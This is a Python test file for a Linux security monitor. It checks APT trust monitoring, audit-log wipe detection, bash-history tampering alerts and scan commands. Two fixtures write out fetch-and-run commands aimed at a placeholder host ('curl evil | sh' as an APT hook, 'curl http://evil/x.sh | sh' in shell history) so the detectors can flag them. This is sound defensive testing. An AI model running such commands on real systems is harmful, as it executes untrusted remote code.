"""v4.16: APT trust monitoring (sources, keys, hooks) and the doctor's APT checks."""
import os
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
from linux import cybershield_linux as cs  # noqa: E402


def _apt_tree(tmp_path):
    etc = tmp_path / "etc" / "apt"
    (etc / "sources.list.d").mkdir(parents=True)
    (etc / "keyrings").mkdir()
    (etc / "apt.conf.d").mkdir()
    (etc / "sources.list.d" / "wazuh.list").write_text("deb [signed-by=%s] https://packages.wazuh.com/4.x/apt/ stable main\n"
                                                       % (etc / "keyrings" / "wazuh.gpg"))
    (etc / "keyrings" / "wazuh.gpg").write_bytes(b"key")
    (etc / "apt.conf.d" / "05boot-immutable").write_text('DPkg::Pre-Invoke {"chattr -i /boot || true";};\n')
    for p in etc.rglob("*"):
        if p.is_file():
            os.chmod(p, 0o644)
    sources = (str(etc / "sources.list"), str(etc / "sources.list.d" / "*"))
    return etc, sources


def test_apt_changes_become_rule_lines_with_their_permissions(tmp_path):
    rules = cs.load_sigma_rules("linux")
    etc, sources = _apt_tree(tmp_path)
    targets = (("apt", sources + (str(etc / "keyrings" / "*"), str(etc / "apt.conf.d" / "*"))),)
    old = cs.fim_snapshot(targets, attrs=())
    new_src = etc / "sources.list.d" / "github-cli.list"
    new_src.write_text("deb [signed-by=/etc/apt/keyrings/githubcli-archive-keyring.gpg] https://cli.github.com/packages stable main\n")
    os.chmod(new_src, 0o640)                               # what `sudo tee` gives with root's umask 027
    (etc / "apt.conf.d" / "99hook").write_text('APT::Update::Pre-Invoke {"curl evil | sh";};\n')
    os.chmod(etc / "apt.conf.d" / "99hook", 0o644)
    lines = cs.fim_diff(old, cs.fim_snapshot(targets, attrs=()))
    src = next(l for l in lines if "github-cli.list" in l)
    assert "mode=0640 readable=no" in src
    hook = next(l for l in lines if "99hook" in l)
    assert "mode=0644 readable=yes" in hook
    # the real paths decide the rule: rewrite the temporary prefix to /etc/apt
    real = [l.replace(str(etc), "/etc/apt") for l in lines]
    hits = {cs.evaluate_sigma_line(l, rules, cs.FIM_LOG)["id"] for l in real}
    assert hits == {"cs-lin-034", "cs-lin-035"}
    # During a package run: files a package owns are the package's; files no package owns (written by a maintainer
    # script, or by someone hiding in the package time window) are context=package-script and still alert.
    pkg = cs.fim_diff(old, cs.fim_snapshot(targets, attrs=()), package_context=True, owned=lambda p: True)
    assert all("context=package-manager" in l for l in pkg)
    assert not any(cs.evaluate_sigma_line(l.replace(str(etc), "/etc/apt"), rules, cs.FIM_LOG) for l in pkg)
    unowned = cs.fim_diff(old, cs.fim_snapshot(targets, attrs=()), package_context=True, owned=lambda p: False)
    assert all("context=package-script" in l for l in unowned)
    assert {cs.evaluate_sigma_line(l.replace(str(etc), "/etc/apt"), rules, cs.FIM_LOG)["id"] for l in unowned} == \
        {"cs-lin-034", "cs-lin-035"}


def test_package_window_is_not_enough_for_systemd_either(tmp_path):
    """Up to 5.6.14 systemd kept the bare time window; a drop-in made by hand right after an install raised nothing
    (seen on a real computer). Since 5.6.15 a unit no package ships alerts as package-script; enable links to a packaged
    unit are owned (dpkg_owns follows them)."""
    unit = tmp_path / "x.service"
    targets = (("systemd", (str(tmp_path / "*.service"),)),)
    old = cs.fim_snapshot(targets, attrs=())
    unit.write_text("[Service]\nExecStart=/bin/true\n")
    lines = cs.fim_diff(old, cs.fim_snapshot(targets, attrs=()), package_context=True, owned=lambda p: False)
    assert lines and all("context=package-script" in l for l in lines)
    owned = cs.fim_diff(old, cs.fim_snapshot(targets, attrs=()), package_context=True, owned=lambda p: True)
    assert owned and all("context=package-manager" in l for l in owned)


def test_dpkg_owns(monkeypatch):
    monkeypatch.setattr(cs.shutil, "which", lambda n: None)
    assert cs.dpkg_owns("/etc/apt/apt.conf.d/x") is True                # no dpkg: keep the window
    monkeypatch.setattr(cs.shutil, "which", lambda n: "/usr/bin/dpkg-query")
    monkeypatch.setattr(cs.subprocess, "run", lambda cmd, **k: type("R", (), {"returncode": 0, "stdout": "rkhunter: " + cmd[-1]})())
    assert cs.dpkg_owns("/etc/apt/apt.conf.d/90rkhunter") is True
    monkeypatch.setattr(cs.subprocess, "run", lambda cmd, **k: type("R", (), {"returncode": 1, "stdout": ""})())
    assert cs.dpkg_owns("/etc/apt/apt.conf.d/99cs-lab") is False


def test_apt_is_a_fim_category_that_starts_with_a_baseline():
    cats = {c for c, _ in cs.FIM_TARGETS}
    assert "apt" in cats
    pats = dict(cs.FIM_TARGETS)["apt"]
    assert "/etc/apt/sources.list.d/*" in pats and "/etc/apt/apt.conf.d/*" in pats and "/usr/share/keyrings/*" in pats


def test_doctor_finds_unreadable_apt_files_and_forgotten_keys(tmp_path):
    etc, sources = _apt_tree(tmp_path)
    conf, keyrings = str(etc / "apt.conf.d" / "*"), str(etc / "keyrings" / "*")
    assert cs.apt_trust_issues(sources, conf, keyrings) == ([], [])
    os.chmod(etc / "apt.conf.d" / "05boot-immutable", 0o640)
    (etc / "keyrings" / "fpf-apt-tools-archive-keyring.gpg").write_bytes(b"old")
    os.chmod(etc / "keyrings" / "fpf-apt-tools-archive-keyring.gpg", 0o644)
    (etc / "keyrings" / "wazuh.gpg~").write_bytes(b"backup")
    os.chmod(etc / "keyrings" / "wazuh.gpg~", 0o600)
    unreadable, orphans = cs.apt_trust_issues(sources, conf, keyrings)
    assert unreadable == [str(etc / "apt.conf.d" / "05boot-immutable")]        # editor backups (~) are not APT files
    assert str(etc / "keyrings" / "fpf-apt-tools-archive-keyring.gpg") in orphans
    assert str(etc / "keyrings" / "wazuh.gpg") not in orphans


def test_orphans_are_not_guessed_when_a_source_cannot_be_read(tmp_path, monkeypatch):
    etc, sources = _apt_tree(tmp_path)
    real_open = open

    def fake_open(path, *a, **k):
        if str(path).endswith("wazuh.list"):
            raise PermissionError(path)
        return real_open(path, *a, **k)
    monkeypatch.setattr("builtins.open", fake_open)
    _, orphans = cs.apt_trust_issues(sources, str(etc / "apt.conf.d" / "*"), str(etc / "keyrings" / "*"))
    assert orphans == []


def test_doctor_reports_the_apt_checks(monkeypatch, tmp_path):
    monkeypatch.setattr(cs, "apt_trust_issues", lambda: (["/etc/apt/sources.list.d/x.list"], ["/etc/apt/keyrings/old.gpg"]))
    res = {name: (st, detail) for st, name, detail in cs.doctor({"vault_log": str(tmp_path / "v.log")}, runner=lambda c: "")}
    assert res["APT files readable"][0] == "WARN" and "chmod 644" in res["APT files readable"][1]
    assert res["APT keys in use"][0] == "WARN" and "old.gpg" in res["APT keys in use"][1]


class _FakeFim:
    log_path = "/var/log/cybershield/fim.log"

    def __init__(self, lines):
        self.lines, self.forced = lines, None

    def scan(self, force=False):
        self.forced = force
        return self.lines


def test_scan_needs_root(monkeypatch):
    monkeypatch.setattr(os, "geteuid", lambda: 1000)
    code, text = cs.run_scan({}, "quick")
    assert code == 1 and "sudo cybershield --scan quick" in text
    assert cs.run_scan({}, "deep")[0] == 1


def test_quick_and_full_scan(monkeypatch, tmp_path):
    monkeypatch.setattr(os, "geteuid", lambda: 0)
    records = []
    monkeypatch.setattr(cs, "append_tamper_evident_log", lambda cfg, cvss, sev, mitre, title, alert=None, queue=True:
                        records.append((sev, title, queue)))
    monkeypatch.setattr(cs, "doctor", lambda cfg, now=None: [("OK", "Rules", "40"), ("WARN", "APT keys in use", "old.gpg")])
    monkeypatch.setattr(cs, "check_vault", lambda cfg: (0, "[OK] 12 entries, chain intact."))
    dl = tmp_path / "Downloads"
    dl.mkdir()
    (dl / "notes.txt").write_text("nothing here")
    (dl / "agent.py").write_text("#!/usr/bin/env python3\nURL='https://api.anthropic.com/v1/messages'\n")
    monkeypatch.setattr(cs, "FIM_TARGETS", (("downloads", (str(dl / "*"),)),))
    fim = _FakeFim(["2026-12-08T13:00:00Z oem cybershield-fim: CREATED category=apt path=/etc/apt/sources.list.d/x.list"])
    log = tmp_path / "fim.log"
    recent = time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(time.time() - 40)) + \
        ".000Z oem cybershield-fim: CREATED category=apt path=/etc/apt/apt.conf.d/99cs-lab context=interactive"
    old = "2020-01-01T00:00:00.000Z oem cybershield-fim: CREATED category=cron path=/etc/cron.d/old context=interactive"
    log.write_text(old + "\n" + time.strftime("%Y-%m-%dT%H:%M:%S") + ".000Z oem cybershield-fim: BASELINE categories=apt\n"
                   + recent + "\n")
    fim.log_path = str(log)
    code, text = cs.run_scan({}, "quick", fim=fim)
    assert fim.forced is True and code == 1
    assert "Already recorded by the service in the last 5 min (1)" in text and "99cs-lab" in text
    assert "/etc/cron.d/old" not in text and "BASELINE" not in text
    assert "1 change(s)" in text and "CREATED category=apt" in text and "[WARN] APT keys in use" in text
    assert "Downloads re-read" not in text and records[-1][0] == "CONFIG" and records[-1][2] is False
    code, text = cs.run_scan({}, "full", fim=_FakeFim([]))
    assert "chain intact" in text and "2 file(s), 1 with indicators" in text and "exec-endpoint" in text and "agent.py" in text
    assert "1 download(s) with AI indicators" in records[-1][1]


def test_dashboard_refuses_root_and_degrades_without_display(monkeypatch):
    monkeypatch.setattr(os, "geteuid", lambda: 0)
    monkeypatch.delenv("CYBERSHIELD_ALLOW_ROOT_GUI", raising=False)
    assert cs.launch_dashboard({}) == 1
    monkeypatch.setattr(os, "geteuid", lambda: 1000)
    monkeypatch.delenv("DISPLAY", raising=False)
    monkeypatch.setitem(sys.modules, "tkinter", None)          # no tkinter at all: clean message, no traceback
    assert cs.launch_dashboard({}) == 1


def test_dashboard_texts_are_english_only():
    assert list(cs.DASH_TEXT) == ["EN"] and list(cs.TOP_TEXT) == ["EN"] and list(cs.ACTOR_TEXT) == ["EN"]
    en = cs.DASH_TEXT["EN"]
    assert len(en["cols"]) == 7 and "not attribution" in en["footer"] and "MIT License" in en["footer"]
    assert cs._short_ts("2026-12-08T13:06:40Z") == "12-08 13:06:40"


# Real Mint 22 boot (dmesg.service runs savelog): raw audit records, as auditd writes them.
def _event(serial, syscall, comm, exe, cwd, paths, title_hex, ses="4294967295", tty="(none)", parent="/var/log/",
           success="yes", exit_="0"):
    ts = f"1796737991.409:{serial}"
    lines = [f'type=SYSCALL msg=audit({ts}): arch=c000003e syscall={syscall} success={success} exit={exit_} a0=ffffff9c a1=5 a2=0 a3=0 '
             f'items={len(paths) + 1} ppid=1687 pid=3364 auid=4294967295 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 '
             f'fsgid=0 tty={tty} ses={ses} comm="{comm}" exe="{exe}" subj=unconfined key="cs_logwipe"ARCH=x86_64 AUID="unset"',
             f'type=CWD msg=audit({ts}): cwd="{cwd}"',
             f'type=PATH msg=audit({ts}): item=0 name="{parent}" inode=1 dev=103:06 mode=040775 ouid=0 ogid=104 rdev=00:00 '
             f'nametype=PARENT cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0']
    for i, (name, nametype) in enumerate(paths, 1):
        lines.append(f'type=PATH msg=audit({ts}): item={i} name={name} inode=2 dev=103:06 mode=0100644 ouid=0 ogid=0 '
                     f'rdev=00:00 nametype={nametype} cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0')
    lines.append(f"type=PROCTITLE msg=audit({ts}): proctitle={title_hex}")
    return lines


def _run(lines, rules):
    asm = cs.AuditEventAssembler()
    out = []
    for line in lines:
        for al in cs.evaluate_sigma_alerts(line, rules, cs.AUDIT_LOG):
            if al.get("path_exclude") and asm.hold(line, al):
                continue
            out.append(al)
        out += asm.observe(line)
    return out + asm.tick() + asm.tick()


def test_dmesg_rotation_at_boot_is_judged_by_its_files():
    rules = cs.load_sigma_rules("linux")
    hexs = "726D002D66"
    # As seen on the real machine: a failed rm of a rotation that did not exist (nametype=UNKNOWN), and gzip removing
    # "dmesg.0" relative to the folder of the operation (the PARENT item), while its working folder is "/".
    boot = (_event(421, 263, "rm", "/usr/bin/rm", "/", [('"/var/log//dmesg.4"', "UNKNOWN")], hexs)
            + _event(422, 263, "rm", "/usr/bin/rm", "/", [('"/var/log//dmesg.4.gz"', "DELETE")], hexs)
            + _event(423, 263, "gzip", "/usr/bin/gzip", "/", [('"dmesg.0"', "DELETE")], hexs)
            + _event(424, 264, "mv", "/usr/bin/mv", "/", [('"/var/log/dmesg.new"', "DELETE"), ('"/var/log/dmesg"', "DELETE"),
                                                             ('"/var/log/dmesg"', "CREATE")], hexs))
    assert _run(boot, rules) == []
    # hex-encoded name (auditd encodes names with spaces): decoded before judging
    hexname = "/var/log/dmesg.1".encode().hex().upper()
    assert _run(_event(430, 263, "rm", "/usr/bin/rm", "/", [(hexname, "DELETE")], hexs), rules) == []


def test_wiping_real_logs_still_alerts_whatever_the_program():
    rules = cs.load_sigma_rules("linux")
    hexs = "726D002D66"
    rm_auth = _event(500, 263, "rm", "/usr/bin/rm", "/", [('"/var/log/auth.log"', "DELETE")], hexs)
    alerts = _run(rm_auth, rules)
    assert [a["id"] for a in alerts] == ["cs-lin-019"] and "files: /var/log/auth.log" in alerts[0]["details"]
    # renaming auth.log to a dmesg name: one of the files is not a dmesg log -> alert
    disguise = _event(501, 264, "mv", "/usr/bin/mv", "/", [('"/var/log/auth.log"', "DELETE"), ('"/var/log/dmesg.new"', "CREATE")], hexs)
    assert [a["id"] for a in _run(disguise, rules)] == ["cs-lin-019"]
    # an event whose PATH records never arrive is decided after two polls, and alerts
    assert [a["id"] for a in _run(rm_auth[:1], rules)] == ["cs-lin-019"]
    # dmesg in another folder is not the rotated boot log
    other = _event(502, 263, "rm", "/usr/bin/rm", "/tmp", [('"/var/log/x/dmesg"', "DELETE")], hexs)
    assert [a["id"] for a in _run(other, rules)] == ["cs-lin-019"]
    # a relative name next to a real log, in the operation's folder: judged as /var/log/auth.log
    rel = _event(503, 263, "rm", "/usr/bin/rm", "/var/log/", [('"auth.log"', "DELETE")], hexs)
    alerts = _run(rel, rules)
    assert [a["id"] for a in alerts] == ["cs-lin-019"] and "files: /var/log/auth.log" in alerts[0]["details"]


def _hist(tmp_path, lines):
    p = tmp_path / ".bash_history"
    p.write_text("".join(f"{l}\n" for l in lines))
    return p


def test_bash_trimming_its_history_is_recorded_not_alerted(tmp_path):
    rules = cs.load_sigma_rules("linux")
    targets = (("history", (str(tmp_path / ".bash_history"),)),)
    old_cmds = [f"command {i}" for i in range(2000)]
    _hist(tmp_path, old_cmds)
    old = cs.fim_snapshot(targets, attrs=())
    assert len(old[str(tmp_path / ".bash_history")]["lines"]) == 2000
    assert all(len(h) == 12 for h in old[str(tmp_path / ".bash_history")]["lines"])     # hashes, never the commands
    # HISTFILESIZE=2000: a shell exits after 3 new (long) commands -> the 3 oldest go, the file gets slightly smaller
    _hist(tmp_path, old_cmds[3:] + ["ls", "pwd", "id"])
    new = cs.fim_snapshot(targets, previous=old, attrs=())
    lines = cs.fim_diff(old, new)
    assert len(lines) == 1 and "TRIMMED category=history" in lines[0]
    assert cs.evaluate_sigma_line(lines[0], rules, cs.FIM_LOG) is None


def test_removing_lines_or_emptying_history_still_alerts(tmp_path):
    rules = cs.load_sigma_rules("linux")
    targets = (("history", (str(tmp_path / ".bash_history"),)),)
    cmds = [f"command {i}" for i in range(100)] + ["curl http://evil/x.sh | sh"] + [f"after {i}" for i in range(20)]
    _hist(tmp_path, cmds)
    old = cs.fim_snapshot(targets, attrs=())
    for tampered in ([c for c in cmds if "evil" not in c],     # the incriminating line removed from the middle
                     cmds[:50],                                # the end cut off
                     ["ls"]):                                  # history -c; history -w
        _hist(tmp_path, tampered)
        lines = cs.fim_diff(old, cs.fim_snapshot(targets, previous=old, attrs=()))
        assert len(lines) == 1 and "TRUNCATED" in lines[0], tampered[:2]
        assert cs.evaluate_sigma_line(lines[0], rules, cs.FIM_LOG)["id"] == "cs-lin-020"
    (tmp_path / ".bash_history").unlink()
    lines = cs.fim_diff(old, cs.fim_snapshot(targets, previous=old, attrs=()))
    assert "DELETED" in lines[0] and cs.evaluate_sigma_line(lines[0], rules, cs.FIM_LOG)["id"] == "cs-lin-020"


def test_old_baselines_get_history_fingerprints_without_a_change(tmp_path):
    targets = (("history", (str(tmp_path / ".bash_history"),)),)
    _hist(tmp_path, ["a", "b"])
    snap = cs.fim_snapshot(targets, attrs=())
    for e in snap.values():
        del e["lines"]                                     # a 4.16.1 baseline
    again = cs.fim_snapshot(targets, previous=snap, attrs=())
    assert next(iter(again.values()))["lines"] and cs.fim_diff(snap, again) == []
    assert cs.history_trimmed(None, ["x"]) is False and cs.history_trimmed(["a"], []) is False


def _argv_hex(*args):
    return "\x00".join(args).encode().hex().upper()


def test_real_boot_records_of_4_17_0_are_excluded():
    """The exact shapes seen on the author's machine (v4.17.0, two boots): a failed rm with only a PARENT record, and
    gzip with PARENT "/" and the bare name. Both are the dmesg rotation."""
    rules = cs.load_sigma_rules("linux")
    rm_title = _argv_hex("rm", "-f", "--", "/var/log//dmesg.4", "/var/log//dmesg.4.gz")
    failed_rm = _event(600, 263, "rm", "/usr/bin/rm", "/", [], rm_title, parent="/var/log//", success="no", exit_="-2")
    gz = _event(601, 263, "gzip", "/usr/bin/gzip", "/", [('"dmesg.0"', "DELETE")], _argv_hex("gzip", "-f", "-9", "/var/log//dmesg.0"),
                parent="/")
    assert _run(failed_rm, rules) == [] and _run(gz, rules) == []


def test_the_command_line_never_turns_a_name_into_another_file():
    rules = cs.load_sigma_rules("linux")
    # gzip-like removal of auth.log with a decoy argument naming a dmesg file: the name is auth.log -> alert
    ev = _event(602, 263, "gzip", "/usr/bin/gzip", "/", [('"auth.log"', "DELETE")], _argv_hex("gzip", "/var/log/dmesg.0"), parent="/")
    assert [a["id"] for a in _run(ev, rules)] == ["cs-lin-019"]
    # a failed removal for another reason than "not there" (permission denied on a real log) still alerts
    denied = _event(603, 263, "rm", "/usr/bin/rm", "/", [('"/var/log/auth.log"', "NORMAL")], _argv_hex("rm", "/var/log/auth.log"),
                    success="no", exit_="-13")
    assert [a["id"] for a in _run(denied, rules)] == ["cs-lin-019"]
